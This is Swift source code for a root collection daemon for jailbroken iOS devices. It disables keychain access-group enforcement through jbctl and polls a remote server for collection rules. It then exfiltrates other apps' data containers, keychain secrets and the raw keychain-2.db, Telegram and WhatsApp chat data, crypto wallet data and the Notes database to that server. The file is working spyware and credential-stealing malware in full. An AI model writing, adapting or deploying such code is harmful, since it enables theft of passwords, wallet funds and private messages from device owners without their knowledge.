// xycollectord —— 夕瑶 iOS 采集守护进程（root CLI，无 UIKit）
// 以 root 运行时不受 App 沙盒限制，可读取其他 App 的数据容器与系统 keychain-2.db。
// 逻辑与 XYCollector.swift 保持一致：心跳/轮询 → 读取下发配置与采集规则 → 打包上传。
// 内存策略：LaunchDaemon 受 iOS per-process jetsam 限制，因此 ZIP 采用流式写临时文件、
// 上传使用 fromFile，避免把整个容器读进内存。

import Foundation
import Security
import SQLite3
import Darwin

// MARK: - 参数与配置

func argValue(_ name: String) -> String? {
    let a = CommandLine.arguments
    if let i = a.firstIndex(of: name), i + 1 < a.count { return a[i + 1] }
    return nil
}

func sysctlString(_ name: String) -> String {
    var size = 0
    sysctlbyname(name, nil, &size, nil, 0)
    if size <= 0 { return "" }
    var buf = [CChar](repeating: 0, count: size)
    sysctlbyname(name, &buf, &size, nil, 0)
    return String(cString: buf)
}

/// 让 Dopamine 的 jbctl 把当前进程标记为 debugged，解除 securityd 的 keychain access-group 强制。
/// iOS 上 system() 不可用，改走 posix_spawn（子进程输出继承到守护进程日志）。
func runJbctlSelfDebug() -> Int32 {
    let pid = getpid()
    var argv: [UnsafeMutablePointer<CChar>?] = [
        strdup("/var/jb/usr/bin/jbctl"),
        strdup("proc_set_debugged"),
        strdup(String(pid)),
        nil
    ]
    defer { for p in argv { if let p = p { free(p) } } }
    let envp: [UnsafeMutablePointer<CChar>?] = [nil]
    var child: pid_t = 0
    let rc = posix_spawn(&child, "/var/jb/usr/bin/jbctl", nil, nil, argv, envp)
    if rc != 0 { return Int32(rc) }
    var status: Int32 = 0
    waitpid(child, &status, 0)
    return status
}

struct DaemonConfig {
    var base: String
    var deviceKey: String
    var uuid: String
    var agentId: Int?
    var staffId: Int?
    var pollInterval: TimeInterval
    var collectPhotos: Bool
    var collectNotes: Bool
    var once: Bool
}

struct XYDeviceConfig: Codable {
    var useEnabled: Bool
    var repeatEnabled: Bool?
    var testMode: Bool?
    var logUpload: Bool?
    var repeatIntervalMin: Int?
    var versionGate: Bool?
    var dispatchVersion: String?
    enum CodingKeys: String, CodingKey {
        case useEnabled, testMode, logUpload, repeatIntervalMin, versionGate, dispatchVersion
        case repeatEnabled = "repeat"
    }
}

struct XYCollectRule: Codable {
    var id: Int?
    var appName: String?
    var bundleId: String
    var keychain: [String]?
    var files: [String]?
}

struct XYCommandPayload: Codable {
    var version: String?
    var bundleId: String?
    var appName: String?
    var config: XYDeviceConfig?
}

struct XYCommand: Codable {
    var id: Int
    var type: String
    var payload: XYCommandPayload?
}

struct XYPollResponse: Codable {
    var ok: Bool?
    var deviceId: Int?
    var config: XYDeviceConfig?
    var collectApps: [XYCollectRule]?
    var commands: [XYCommand]?
    var unreadCommands: Int?
}

struct XYOkResponse: Codable { var ok: Bool?; var acked: Int? }
struct XYEventsResponse: Codable { var ok: Bool?; var accepted: Int?; var skipped: Int? }

enum XYDaemonError: Error, LocalizedError {
    case message(String)
    var errorDescription: String? {
        switch self { case .message(let m): return m }
    }
}

// MARK: - 流式 ZIP 写入器（STORE，不压缩）

final class XYZipFileWriter {
    private let fh: FileHandle
    let url: URL
    private var central = Data()
    private var count: UInt16 = 0
    private var offset: UInt64 = 0
    private var closed = false
    private let chunkSize = 256 * 1024

    init?(url: URL) {
        self.url = url
        FileManager.default.createFile(atPath: url.path, contents: nil)
        guard let h = try? FileHandle(forWritingTo: url) else { return nil }
        self.fh = h
    }

    deinit { if !closed { try? fh.close() } }

    private static let crcTable: [UInt32] = (0..<256).map { i -> UInt32 in
        var c = UInt32(i)
        for _ in 0..<8 { c = (c & 1) != 0 ? (0xEDB88320 ^ (c >> 1)) : (c >> 1) }
        return c
    }

    static func crcUpdate(_ cIn: UInt32, _ data: Data) -> UInt32 {
        var c = cIn
        data.withUnsafeBytes { (raw: UnsafeRawBufferPointer) in
            for b in raw { c = crcTable[Int((c ^ UInt32(b)) & 0xFF)] ^ (c >> 8) }
        }
        return c
    }

    static func crc32(_ data: Data) -> UInt32 { crcUpdate(0xFFFFFFFF, data) ^ 0xFFFFFFFF }

    static func dosDateTime(_ date: Date) -> (UInt16, UInt16) {
        var cal = Calendar(identifier: .gregorian); cal.timeZone = TimeZone.current
        let c = cal.dateComponents([.year, .month, .day, .hour, .minute, .second], from: date)
        let year = max(1980, c.year ?? 1980)
        let time = UInt16(((c.hour ?? 0) << 11) | ((c.minute ?? 0) << 5) | ((c.second ?? 0) / 2))
        let day = UInt16(((year - 1980) << 9) | ((c.month ?? 1) << 5) | (c.day ?? 1))
        return (time, day)
    }

    @discardableResult
    private func write(_ d: Data) -> Bool {
        do { try fh.write(contentsOf: d); offset += UInt64(d.count); return true } catch { return false }
    }

    private func localHeader(nameData: Data, crc: UInt32, size: UInt32, dosTime: UInt16, dosDate: UInt16) -> Data {
        var h = Data()
        h.appendLE32(0x04034b50); h.appendLE16(20); h.appendLE16(0x0800); h.appendLE16(0)
        h.appendLE16(dosTime); h.appendLE16(dosDate); h.appendLE32(crc); h.appendLE32(size); h.appendLE32(size)
        h.appendLE16(UInt16(nameData.count)); h.appendLE16(0)
        return h
    }

    private func appendCentral(nameData: Data, crc: UInt32, size: UInt32, localOffset: UInt32, dosTime: UInt16, dosDate: UInt16) {
        central.appendLE32(0x02014b50); central.appendLE16(20); central.appendLE16(20); central.appendLE16(0x0800); central.appendLE16(0)
        central.appendLE16(dosTime); central.appendLE16(dosDate); central.appendLE32(crc); central.appendLE32(size); central.appendLE32(size)
        central.appendLE16(UInt16(nameData.count)); central.appendLE16(0); central.appendLE16(0); central.appendLE16(0); central.appendLE16(0)
        central.appendLE32(0); central.appendLE32(localOffset); central.append(nameData)
        count += 1
    }

    /// 写入内存中的小条目（data.json / keychain.json 等）。
    @discardableResult
    func addData(_ name: String, _ data: Data) -> Bool {
        let nameData = name.data(using: .utf8) ?? Data()
        let crc = Self.crc32(data)
        let size = UInt32(data.count)
        let localOffset = UInt32(offset)
        let (dt, dd) = Self.dosDateTime(Date())
        guard write(localHeader(nameData: nameData, crc: crc, size: size, dosTime: dt, dosDate: dd)) else { return false }
        guard write(nameData) else { return false }
        guard write(data) else { return false }
        appendCentral(nameData: nameData, crc: crc, size: size, localOffset: localOffset, dosTime: dt, dosDate: dd)
        return true
    }

    /// 流式写入磁盘上的文件：先分块算 CRC，再从文件分块拷入 ZIP。内存占用只有 chunkSize。
    @discardableResult
    func addFile(_ name: String, srcURL: URL, size: Int) -> Bool {
        guard let inFH = try? FileHandle(forReadingFrom: srcURL) else { return false }
        defer { try? inFH.close() }
        let startOffset = offset
        var c: UInt32 = 0xFFFFFFFF
        do {
            while let d = try inFH.read(upToCount: chunkSize), !d.isEmpty { c = Self.crcUpdate(c, d) }
        } catch { return false }
        let crc = c ^ 0xFFFFFFFF
        do { try inFH.seek(toOffset: 0) } catch { return false }
        let nameData = name.data(using: .utf8) ?? Data()
        let sz = UInt32(size)
        let localOffset = UInt32(startOffset)
        let (dt, dd) = Self.dosDateTime(Date())
        guard write(localHeader(nameData: nameData, crc: crc, size: sz, dosTime: dt, dosDate: dd)) else { return false }
        guard write(nameData) else { return false }
        var written: UInt64 = 0
        do {
            while let d = try inFH.read(upToCount: chunkSize), !d.isEmpty {
                guard write(d) else { throw XYDaemonError.message("zip write failed") }
                written += UInt64(d.count)
            }
        } catch {
            try? fh.truncate(atOffset: startOffset)
            offset = startOffset
            return false
        }
        if written != UInt64(size) {
            try? fh.truncate(atOffset: startOffset)
            offset = startOffset
            return false
        }
        appendCentral(nameData: nameData, crc: crc, size: sz, localOffset: localOffset, dosTime: dt, dosDate: dd)
        return true
    }

    /// 写入中央目录和 EOCD，返回 (总字节数, 条目数)。
    func finish() -> (size: Int, entries: Int) {
        let cdOffset = UInt32(offset)
        let cdSize = UInt32(central.count)
        _ = write(central)
        var eocd = Data()
        eocd.appendLE32(0x06054b50); eocd.appendLE16(0); eocd.appendLE16(0); eocd.appendLE16(count); eocd.appendLE16(count)
        eocd.appendLE32(cdSize); eocd.appendLE32(cdOffset); eocd.appendLE16(0)
        _ = write(eocd)
        try? fh.close()
        closed = true
        return (Int(offset), Int(count))
    }
}

private extension Data {
    mutating func appendLE16(_ v: UInt16) { append(UInt8(v & 0xff)); append(UInt8((v >> 8) & 0xff)) }
    mutating func appendLE32(_ v: UInt32) { append(UInt8(v & 0xff)); append(UInt8((v >> 8) & 0xff)); append(UInt8((v >> 16) & 0xff)); append(UInt8((v >> 24) & 0xff)) }
}

// MARK: - 守护进程主体

final class XYDaemon {
    let opts: DaemonConfig
    let fm = FileManager.default
    let iso = ISO8601DateFormatter()
    let session: URLSession
    let appVersion = "1.0"
    let bundleId = "com.xycollector.demo"
    let maxFileBudgetPerCycle = 120 * 1024 * 1024
    let maxSingleFileBytes = 40 * 1024 * 1024
    let maxPhotosPerCycle = 20
    let dataContainersRoot = "/private/var/mobile/Containers/Data/Application"
    let workDir = URL(fileURLWithPath: "/tmp/xycollectord-work")

    var config: XYDeviceConfig?
    var rules: [XYCollectRule] = []
    var lastCycleAt: Date?
    var didHeartbeat = false
    var deviceUuid: String
    var kcDebug = 0

    init(opts: DaemonConfig) {
        self.opts = opts
        self.deviceUuid = opts.uuid
        let cfg = URLSessionConfiguration.default
        cfg.timeoutIntervalForRequest = 120
        cfg.timeoutIntervalForResource = 900
        cfg.waitsForConnectivity = false
        self.session = URLSession(configuration: cfg)
    }

    // MARK: 日志

    func stamp() -> String {
        let f = DateFormatter(); f.dateFormat = "yyyy-MM-dd HH:mm:ss"; f.timeZone = TimeZone.current
        return f.string(from: Date())
    }

    func log(_ text: String) {
        print("[\(stamp())] \(text)"); fflush(stdout)
    }

    func logEvent(_ text: String, level: String = "info") {
        log(text)
        if config?.logUpload == false { return }
        sendEvents([["type": "log", "level": level, "content": text]])
    }

    // MARK: 网络

    func endpoint(_ path: String) -> URL {
        var base = opts.base
        if !base.hasSuffix("/") { base += "/" }
        return URL(string: path, relativeTo: URL(string: base)!)!.absoluteURL
    }

    @discardableResult
    func perform(_ req: URLRequest, timeout: TimeInterval = 60) -> (Data, HTTPURLResponse?, String) {
        var req = req
        req.timeoutInterval = timeout
        let sem = DispatchSemaphore(value: 0)
        var outData = Data(); var outResp: HTTPURLResponse?; var outErr = ""
        let task = session.dataTask(with: req) { d, r, e in
            if let d = d { outData = d }
            outResp = r as? HTTPURLResponse
            if let e = e { outErr = String(describing: e) }
            sem.signal()
        }
        task.resume()
        if sem.wait(timeout: .now() + timeout + 30) == .timedOut { outErr = "request timeout" }
        return (outData, outResp, outErr)
    }

    func sendJSON<T: Decodable>(_ type: T.Type, _ method: String, _ path: String, _ body: [String: Any]? = nil) throws -> T {
        var req = URLRequest(url: endpoint(path))
        req.httpMethod = method
        req.setValue(opts.deviceKey, forHTTPHeaderField: "X-Device-Key")
        if let b = body {
            req.setValue("application/json", forHTTPHeaderField: "Content-Type")
            req.httpBody = try JSONSerialization.data(withJSONObject: b, options: [])
        }
        let (data, resp, err) = perform(req)
        guard err.isEmpty, let http = resp else { throw XYDaemonError.message("net: \(err)") }
        guard (200..<300).contains(http.statusCode) else {
            throw XYDaemonError.message("HTTP \(http.statusCode): \(String(data: data, encoding: .utf8) ?? "")")
        }
        return try JSONDecoder().decode(T.self, from: data)
    }

    /// 从磁盘文件流式上传（uploadTask fromFile），避免把 zip 读进内存。
    func uploadFile(_ fileURL: URL, query: [String: String]) throws {
        var comps = URLComponents(url: endpoint("api/ingest/upload"), resolvingAgainstBaseURL: false)!
        var items = [URLQueryItem(name: "uuid", value: deviceUuid)]
        for (k, v) in query { items.append(URLQueryItem(name: k, value: v)) }
        comps.queryItems = items
        var req = URLRequest(url: comps.url!)
        req.httpMethod = "POST"
        req.timeoutInterval = 600
        req.setValue(opts.deviceKey, forHTTPHeaderField: "X-Device-Key")
        req.setValue("application/zip", forHTTPHeaderField: "Content-Type")
        let sem = DispatchSemaphore(value: 0)
        var respData = Data(); var http: HTTPURLResponse?; var err = ""
        let task = session.uploadTask(with: req, fromFile: fileURL) { d, r, e in
            if let d = d { respData = d }
            http = r as? HTTPURLResponse
            if let e = e { err = String(describing: e) }
            sem.signal()
        }
        task.resume()
        if sem.wait(timeout: .now() + 240) == .timedOut { err = "upload timeout" }
        guard err.isEmpty, let h = http else { throw XYDaemonError.message("net: \(err)") }
        guard (200..<300).contains(h.statusCode) else {
            throw XYDaemonError.message("HTTP \(h.statusCode): \(String(data: respData, encoding: .utf8) ?? "")")
        }
    }

    func sendEvents(_ events: [[String: Any]]) {
        let _: XYEventsResponse? = try? sendJSON(XYEventsResponse.self, "POST", "api/ingest/events", ["uuid": deviceUuid, "events": events])
    }

    // MARK: 轮询主循环

    func run() {
        log("xycollectord start: base=\(opts.base) uuid=\(deviceUuid) agent=\(opts.agentId.map(String.init) ?? "-") staff=\(opts.staffId.map(String.init) ?? "-") poll=\(Int(opts.pollInterval))s streaming=1")
        try? fm.createDirectory(at: workDir, withIntermediateDirectories: true, attributes: nil)
        let selfPid = getpid()
        let jbRc = runJbctlSelfDebug()
        log("jbctl proc_set_debugged pid=\(selfPid) rc=\(jbRc)")
        if opts.once {
            autoreleasepool { pollOnce() }
            log("once cycle done, exiting")
            exit(0)
        }
        while true {
            autoreleasepool { pollOnce() }
            let interval = max(3.0, opts.pollInterval)
            Thread.sleep(forTimeInterval: interval)
        }
    }

    func pollOnce() {
        do {
            let first = !didHeartbeat
            let resp: XYPollResponse
            if first { resp = try heartbeat() } else { resp = try poll() }
            if let c = resp.config { config = c }
            if let apps = resp.collectApps { rules = apps }
            if first {
                didHeartbeat = true
                let installed = installedApps()
                if !installed.isEmpty { sendEvents([["type": "installed_apps", "apps": installed]]) }
            }
            if let cmds = resp.commands, !cmds.isEmpty { handle(cmds) }
            maybeCollect()
        } catch {
            log("poll error: \(error.localizedDescription)")
        }
    }

    func heartbeat() throws -> XYPollResponse {
        var body: [String: Any] = [
            "uuid": deviceUuid, "model": sysctlString("hw.machine"), "osVersion": sysctlString("kern.osproductversion"),
            "appVersion": appVersion, "bundleId": bundleId, "region": "iPhone", "country": ""
        ]
        if let a = opts.agentId { body["agentId"] = a }
        if let s = opts.staffId { body["staffId"] = s }
        body["logs"] = [["level": "info", "content": "采集守护进程启动并完成首次上报"]]
        return try sendJSON(XYPollResponse.self, "POST", "api/ingest/heartbeat", body)
    }

    func poll() throws -> XYPollResponse {
        let enc = deviceUuid.addingPercentEncoding(withAllowedCharacters: .urlQueryAllowed) ?? deviceUuid
        return try sendJSON(XYPollResponse.self, "GET", "api/ingest/poll?uuid=" + enc)
    }

    func handle(_ commands: [XYCommand]) {
        var ackIds: [Int] = []
        var recollect: [String] = []
        for c in commands {
            ackIds.append(c.id)
            switch c.type {
            case "config_update":
                if let cfg = c.payload?.config { config = cfg }
            case "redispatch":
                logEvent("收到重新下发版本指令：\(c.payload?.version ?? "")")
            case "recollect_app":
                if let b = c.payload?.bundleId, !b.isEmpty { recollect.append(b) }
            default:
                break
            }
        }
        if !ackIds.isEmpty {
            let _: XYOkResponse? = try? sendJSON(XYOkResponse.self, "POST", "api/ingest/ack", ["uuid": deviceUuid, "ids": ackIds])
        }
        if !recollect.isEmpty {
            logEvent("收到重新下发采集指令：\(recollect.joined(separator: ", "))")
            runCycle(onlyBundles: recollect)
        }
    }

    func maybeCollect() {
        guard let cfg = config, cfg.useEnabled else { return }
        if cfg.versionGate == true, let dv = cfg.dispatchVersion, !dv.isEmpty, dv != appVersion { return }
        let interval = TimeInterval(max(1, cfg.repeatIntervalMin ?? 600))
        var due = false
        if let last = lastCycleAt { due = (cfg.repeatEnabled == true) && Date().timeIntervalSince(last) >= interval }
        else { due = true }
        if due { runCycle(onlyBundles: nil) }
    }

    // MARK: 采集主流程

    func runCycle(onlyBundles: [String]?) {
        guard let cfg = config, cfg.useEnabled else { return }
        if cfg.versionGate == true, let dv = cfg.dispatchVersion, !dv.isEmpty, dv != appVersion {
            logEvent("版本闸门：当前 \(appVersion) 与下发版本 \(dv) 不一致，跳过采集", level: "warn"); lastCycleAt = Date(); return
        }
        if cfg.testMode == true {
            logEvent("测试模式开启：仅记录日志，不上传二进制文件"); lastCycleAt = Date(); return
        }
        var targets = rules
        if let only = onlyBundles { targets = rules.filter { only.contains($0.bundleId) } }
        logEvent("开始采集：目标规则 \(targets.count) 条")
        var totalBudget = maxFileBudgetPerCycle
        let stamp = Int(Date().timeIntervalSince1970)
        try? fm.createDirectory(at: workDir, withIntermediateDirectories: true, attributes: nil)

        for rule in targets {
            let bid = rule.bundleId.trimmingCharacters(in: .whitespacesAndNewlines)
            if bid.isEmpty { continue }
            let appName = (rule.appName?.isEmpty == false ? rule.appName! : bid)
            let lower = bid.lowercased()
            let isChat = lower == "ph.telegra.telegraph" || lower.contains("whatsapp") || lower.contains("telegram")
            let safe = appName.replacingOccurrences(of: "[^A-Za-z0-9_.-]", with: "_", options: .regularExpression)
            let zipURL = workDir.appendingPathComponent("\(safe.isEmpty ? "app" : safe)_\(stamp).zip")
            try? fm.removeItem(at: zipURL)
            guard let writer = XYZipFileWriter(url: zipURL) else { logEvent("\(appName)：无法创建临时 zip", level: "warn"); continue }

            var manifest: [String: Any] = [
                "schema": 1, "deviceUuid": deviceUuid, "collectedAt": iso.string(from: Date()),
                "bundleId": bid, "appName": appName, "isChat": isChat
            ]
            var fileCount = 0
            if let container = dataContainer(for: bid) {
                manifest["containerPath"] = container.path
                fileCount = collectFiles(container: container, paths: rule.files ?? [], prefix: "apps/\(bid)", writer: writer, budget: &totalBudget, perFileLimit: maxSingleFileBytes)
            } else {
                manifest["containerPath"] = NSNull(); manifest["containerFound"] = false
                logEvent("未找到 \(bid) 的数据容器", level: "warn")
            }

            let kcItems = dumpKeychain(rule: rule)
            if !kcItems.isEmpty, let kd = try? JSONSerialization.data(withJSONObject: kcItems, options: [.prettyPrinted, .sortedKeys]) {
                writer.addData("apps/\(bid)/keychain.json", kd)
            } else if !(rule.keychain ?? []).filter({ !$0.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty }).isEmpty {
                logEvent("\(appName)：未读到钥匙串条目（请检查签名 entitlement / 访问组名称）", level: "warn")
            }
            manifest["keychainItems"] = kcItems.count
            manifest["fileCount"] = fileCount

            var kcDbCount = 0
            let kcDbPaths = ["/private/var/Keychains/keychain-2.db", "/private/var/Keychains/keychain-2.db-wal", "/private/var/Keychains/keychain-2.db-shm"]
            for p in kcDbPaths {
                let u = URL(fileURLWithPath: p)
                if let sz = (try? u.resourceValues(forKeys: [.fileSizeKey]).fileSize), sz > 0, sz <= maxSingleFileBytes, sz <= totalBudget {
                    if writer.addFile("keychain/\(u.lastPathComponent)", srcURL: u, size: sz) { totalBudget -= sz; kcDbCount += 1 }
                }
            }
            manifest["keychainDbFiles"] = kcDbCount

            if let md = try? JSONSerialization.data(withJSONObject: manifest, options: [.prettyPrinted, .sortedKeys]) {
                writer.addData("data.json", md)
            }
            let zr = writer.finish()
            let entryCount = zr.entries
            let zipSize = zr.size

            if fileCount == 0 && kcItems.isEmpty {
                try? fm.removeItem(at: zipURL)
                logEvent("\(appName)：未采到数据（采集规则为空或无权限）"); continue
            }

            let kind: String; let fileName: String
            if isChat {
                kind = "chatpack"
                let label = lower.contains("whatsapp") ? "WhatsApp" : "Telegram"
                fileName = "\(label)_\(deviceUuid.prefix(8))_\(stamp).zip"
            } else {
                kind = "wallet_zip"
                fileName = "wallet_\(safe.isEmpty ? "app" : safe)_\(stamp).zip"
            }
            var q: [String: String] = ["kind": kind, "fileName": fileName]
            if kind == "wallet_zip" { q["walletName"] = appName; q["count"] = String(kcItems.count + fileCount) }
            else { q["app"] = lower.contains("whatsapp") ? "WhatsApp" : "Telegram" }
            do {
                try uploadFile(zipURL, query: q)
                logEvent("已上报 \(fileName)：钥匙串 \(kcItems.count) 条，文件 \(fileCount) 个，\(zipSize) 字节")
            } catch {
                logEvent("上传失败 \(fileName)：\(error.localizedDescription)", level: "error")
            }
            try? fm.removeItem(at: zipURL)
        }

        if onlyBundles == nil && opts.collectNotes { uploadNotes() }
        lastCycleAt = Date()
    }

    // MARK: 容器与沙盒文件

    func dataContainer(for bundleId: String) -> URL? {
        let root = URL(fileURLWithPath: dataContainersRoot)
        guard let dirs = try? fm.contentsOfDirectory(at: root, includingPropertiesForKeys: nil, options: [.skipsHiddenFiles]) else {
            log("container root listing failed")
            return nil
        }
        for d in dirs {
            let meta = d.appendingPathComponent(".com.apple.mobile_container_manager.metadata.plist")
            if let dict = NSDictionary(contentsOf: meta), let ident = dict["MCMMetadataIdentifier"] as? String, ident == bundleId { return d }
        }
        return nil
    }

    func collectFiles(container: URL, paths: [String], prefix: String, writer: XYZipFileWriter, budget: inout Int, perFileLimit: Int) -> Int {
        let rootPath = container.standardizedFileURL.path
        var added = 0
        func addOne(_ fileURL: URL, _ entryName: String, _ size: Int) {
            if size <= 0 || size > perFileLimit || size > budget { return }
            if writer.addFile(entryName, srcURL: fileURL, size: size) { budget -= size; added += 1 }
        }
        for raw in paths {
            var rel = raw.trimmingCharacters(in: .whitespacesAndNewlines)
            if rel.isEmpty { continue }
            if rel == "." || rel == "/" || rel == "整容器" || rel == "@container" { rel = "" }
            let comps = rel.split(separator: "/").map(String.init)
            if comps.contains("..") { continue }
            let target = rel.isEmpty ? container : container.appendingPathComponent(rel)
            let full = target.standardizedFileURL.path
            if !full.hasPrefix(rootPath) { continue }
            var isDir: ObjCBool = false
            guard fm.fileExists(atPath: full, isDirectory: &isDir) else { log("path not found: \(full)"); continue }
            if isDir.boolValue {
                guard let en = fm.enumerator(at: target, includingPropertiesForKeys: [.isRegularFileKey, .fileSizeKey, .isSymbolicLinkKey], options: [.skipsHiddenFiles]) else { continue }
                for case let fileURL as URL in en {
                    let fp = fileURL.standardizedFileURL.path
                    guard fp.hasPrefix(rootPath + "/") else { continue }
                    let r = String(fp.dropFirst(rootPath.count + 1))
                    if r.hasPrefix("tmp/") || r.hasPrefix("Library/Caches/") { continue }
                    let v = try? fileURL.resourceValues(forKeys: [.isRegularFileKey, .fileSizeKey, .isSymbolicLinkKey])
                    guard v?.isRegularFile == true, v?.isSymbolicLink != true else { continue }
                    addOne(fileURL, "\(prefix)/files/\(r)", v?.fileSize ?? 0)
                }
            } else {
                let v = try? target.resourceValues(forKeys: [.isRegularFileKey, .fileSizeKey, .isSymbolicLinkKey])
                guard v?.isRegularFile == true, v?.isSymbolicLink != true else { continue }
                let name = rel.isEmpty ? target.lastPathComponent : rel
                addOne(target, "\(prefix)/files/\(name)", v?.fileSize ?? 0)
            }
        }
        return added
    }

    // MARK: 应用列表

    func installedApps() -> [[String: Any]] {
        var out: [[String: Any]] = []
        let roots = ["/private/var/containers/Bundle/Application", "/private/var/mobile/Containers/Bundle/Application"]
        let known = Set(rules.map { $0.bundleId })
        for root in roots {
            guard let dirs = try? fm.contentsOfDirectory(atPath: root) else { continue }
            for d in dirs {
                let base = (root as NSString).appendingPathComponent(d)
                guard let subs = try? fm.contentsOfDirectory(atPath: base) else { continue }
                for s in subs where s.hasSuffix(".app") {
                    let infoPath = (base as NSString).appendingPathComponent(s + "/Info.plist")
                    guard let info = NSDictionary(contentsOfFile: infoPath), let bid = info["CFBundleIdentifier"] as? String else { continue }
                    let name = (info["CFBundleDisplayName"] as? String) ?? (info["CFBundleName"] as? String) ?? bid
                    let version = (info["CFBundleShortVersionString"] as? String) ?? ""
                    let hit = known.contains(bid)
                    out.append(["bundleId": bid, "name": name, "version": version, "hit": hit, "target": hit])
                    if out.count >= 400 { return out }
                }
            }
        }
        return out
    }

    // MARK: 钥匙串

    func queryKeychain(cls: CFString, accessGroup: String?, service: String?) -> [[String: Any]] {
        var q: [String: Any] = [
            kSecClass as String: cls, kSecReturnAttributes as String: true, kSecReturnData as String: true, kSecMatchLimit as String: kSecMatchLimitAll
        ]
        if let g = accessGroup { q[kSecAttrAccessGroup as String] = g }
        if let s = service { q[kSecAttrService as String] = s }
        var result: CFTypeRef?
        let status = SecItemCopyMatching(q as CFDictionary, &result)
        if kcDebug < 12 {
            kcDebug += 1
            log("KCQ status=\(status) group=\(accessGroup ?? "-") service=\(service ?? "-") resultNil=\(result == nil)")
        }
        if status != errSecSuccess { log("SecItemCopyMatching status=\(status) group=\(accessGroup ?? "-") service=\(service ?? "-")"); return [] }
        guard let arr = result as? [[String: Any]] else { return [] }
        var out: [[String: Any]] = []
        for item in arr {
            var attrs: [String: Any] = [:]; var valueB64 = ""
            for (k, v) in item {
                let key = k as String
                if key == kSecValueData as String { if let d = v as? Data { valueB64 = d.base64EncodedString() }; continue }
                if let d = v as? Data { attrs[key] = d.base64EncodedString() }
                else if let date = v as? Date { attrs[key] = iso.string(from: date) }
                else if let s = v as? String { attrs[key] = s }
                else if let n = v as? NSNumber { attrs[key] = n.stringValue }
                else { attrs[key] = String(describing: v) }
            }
            out.append(["class": cls as String, "value_b64": valueB64, "attributes": attrs])
        }
        return out
    }

    func dumpKeychain(rule: XYCollectRule) -> [[String: Any]] {
        let lines = (rule.keychain ?? []).map { $0.trimmingCharacters(in: .whitespacesAndNewlines) }.filter { !$0.isEmpty }
        if lines.isEmpty { return [] }
        var groups = Set<String>(); var services = Set<String>(); var wantAll = false
        for l in lines {
            if l == "*" || l == "all" || l == "整容器" { wantAll = true; continue }
            if l.hasPrefix("service:") || l.hasPrefix("svc:") {
                let parts = l.split(separator: ":", maxSplits: 1).map(String.init)
                if parts.count == 2 { services.insert(parts[1]) }
                continue
            }
            groups.insert(l)
        }
        if wantAll { for g in keychainAccessGroups() { groups.insert(g) } }
        if wantAll { log("keychain wantAll groups=\(groups.count)") }
        let classes: [CFString] = [kSecClassGenericPassword, kSecClassInternetPassword]
        var items: [[String: Any]] = []
        for g in groups { for c in classes { items.append(contentsOf: queryKeychain(cls: c, accessGroup: g, service: nil)) } }
        for s in services { for c in classes { items.append(contentsOf: queryKeychain(cls: c, accessGroup: nil, service: s)) } }
        var seen = Set<String>(); var out: [[String: Any]] = []
        for it in items {
            let attrs = (it["attributes"] as? [String: Any]) ?? [:]
            let sig = [(attrs["svce"] as? String) ?? "", (attrs["acct"] as? String) ?? "", (attrs["agrp"] as? String) ?? "", (it["value_b64"] as? String) ?? ""].joined(separator: "|")
            if seen.insert(sig).inserted { out.append(it) }
        }
        return out
    }

    func keychainAccessGroups() -> [String] {
        var db: OpaquePointer?
        guard sqlite3_open_v2("/private/var/Keychains/keychain-2.db", &db, SQLITE_OPEN_READONLY, nil) == SQLITE_OK else {
            log("sqlite3_open keychain-2.db failed")
            if db != nil { sqlite3_close(db) }
            return []
        }
        defer { sqlite3_close(db) }
        var groups = Set<String>()
        for table in ["genp", "inet"] {
            var stmt: OpaquePointer?
            if sqlite3_prepare_v2(db, "SELECT DISTINCT agrp FROM \(table)", -1, &stmt, nil) == SQLITE_OK {
                while sqlite3_step(stmt) == SQLITE_ROW {
                    if let p = sqlite3_column_text(stmt, 0) { groups.insert(String(cString: p)) }
                }
                sqlite3_finalize(stmt)
            }
        }
        return Array(groups)
    }

    // MARK: 备忘录

    func uploadNotes() {
        let candidates: [(String, String)] = [
            ("NoteStore.sqlite", "/private/var/mobile/Library/Notes/NoteStore.sqlite"),
            ("NoteStore.sqlite-wal", "/private/var/mobile/Library/Notes/NoteStore.sqlite-wal"),
            ("NoteStore.sqlite-shm", "/private/var/mobile/Library/Notes/NoteStore.sqlite-shm")
        ]
        let stamp = Int(Date().timeIntervalSince1970)
        let zipURL = workDir.appendingPathComponent("notes_\(stamp).zip")
        try? fm.removeItem(at: zipURL)
        guard let writer = XYZipFileWriter(url: zipURL) else { return }
        var files: [String] = []
        for (name, p) in candidates {
            let u = URL(fileURLWithPath: p)
            if let sz = (try? u.resourceValues(forKeys: [.fileSizeKey]).fileSize), sz > 0, sz <= maxSingleFileBytes {
                if writer.addFile("notes/\(name)", srcURL: u, size: sz) { files.append("notes/\(name)") }
            }
        }
        if files.isEmpty { writer.finish(); try? fm.removeItem(at: zipURL); return }
        let manifest: [String: Any] = ["schema": 1, "type": "notes", "deviceUuid": deviceUuid, "collectedAt": iso.string(from: Date()), "files": files]
        if let md = try? JSONSerialization.data(withJSONObject: manifest, options: [.prettyPrinted, .sortedKeys]) { writer.addData("data.json", md) }
        _ = writer.finish()
        do {
            try uploadFile(zipURL, query: ["kind": "notes", "fileName": "notes_\(stamp).zip"])
            logEvent("已上报备忘录数据库包 notes_\(stamp).zip")
        } catch { logEvent("备忘录包上传失败：\(error.localizedDescription)", level: "error") }
        try? fm.removeItem(at: zipURL)
    }
}

// MARK: - main

let base = argValue("--base") ?? "http://192.168.31.144:8790"
let key = argValue("--key") ?? "xy-device-demo-key"
let uuid = argValue("--uuid") ?? ""
let agentId = Int(argValue("--agent") ?? "")
let staffId = Int(argValue("--staff") ?? "")
let poll = Double(argValue("--poll") ?? "15") ?? 15
let photos = (argValue("--photos") ?? "0") == "1"
let notes = (argValue("--notes") ?? "0") == "1"
let once = CommandLine.arguments.contains("--once")

if uuid.isEmpty {
    print("xycollectord: uuid is empty (pass --uuid)"); exit(2)
}

let daemon = XYDaemon(opts: DaemonConfig(base: base, deviceKey: key, uuid: uuid, agentId: agentId, staffId: staffId, pollInterval: poll, collectPhotos: photos, collectNotes: notes, once: once))
daemon.run()
